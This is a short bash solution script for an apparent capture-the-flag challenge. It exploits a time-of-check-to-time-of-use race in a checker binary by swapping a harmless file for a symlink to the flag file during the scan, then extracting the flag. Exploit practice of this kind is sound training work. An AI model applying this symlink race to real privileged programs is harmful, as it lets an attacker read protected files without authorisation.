#!/usr/bin/env bash
# 21 TOCTOU race from a Kali terminal: run the checker on a regular file in the background, and swap the
# path for a symlink to the flag while it 'scans' (ln -sf), before it opens the file.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=21; cd ../public/$N
mkdir -p work; rm -f work/note.txt; echo harmless > work/note.txt
./chall flag.txt || true
./chall work/note.txt > /tmp/o$N &
sleep 0.1; ln -sf ../flag.txt work/note.txt; wait
cat /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
